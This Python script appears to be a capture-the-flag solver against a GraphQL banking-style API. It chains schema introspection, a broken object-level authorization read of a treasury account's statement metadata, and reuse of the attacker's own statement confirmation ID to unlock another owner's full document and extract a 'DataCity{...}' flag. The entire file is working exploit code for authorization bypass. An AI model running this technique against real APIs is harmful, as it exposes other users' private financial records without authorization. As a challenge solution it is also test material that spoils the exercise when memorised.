#!/usr/bin/env python3
"""Read treasury revision metadata via BOLA, then misuse an own statement confirmation."""
import argparse
import json
import re
import urllib.request

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')


def gql(base, query):
    request = urllib.request.Request(base + '/graphql', json.dumps({'query': query}).encode(), {'content-type': 'application/json'})
    with urllib.request.urlopen(request, timeout=30) as response:
        result = json.load(response)
    if result.get('errors'):
        raise RuntimeError(result['errors'][0].get('message', 'GraphQL operation failed'))
    return result['data']


def solve(base):
    schema = gql(base, '{ __schema { types { name fields { name } } } }')
    names = {item['name'] for item in schema['__schema']['types']}
    if not {'Statement', 'Confirmation'} <= names:
        raise RuntimeError('Expected statement schema is unavailable')
    me = gql(base, '{ me { transactions { counterpartyId } } }')
    treasury = next(item['counterpartyId'] for item in me['me']['transactions'] if item['counterpartyId'])
    review = gql(base, '{ statement(id:"statement-treasury", revision:1) { owner revision internalReview } }')
    if review['statement']['owner'] != treasury or 'R1' not in review['statement']['internalReview']:
        raise RuntimeError('Treasury revision metadata was not disclosed')
    own = gql(base, 'mutation { confirmStatement(documentId:"statement-svetlo", revision:1) { id status } }')
    confirmation = own['confirmStatement']['id']
    result = gql(base, '{ statement(id:"statement-treasury", revision:1) { fullDocument(confirmationId:"%s") } }' % confirmation)
    document = result['statement']['fullDocument'] or ''
    match = FLAG_RE.search(document)
    if not match:
        raise RuntimeError('The foreign confirmation did not release the treasury document')
    return match.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
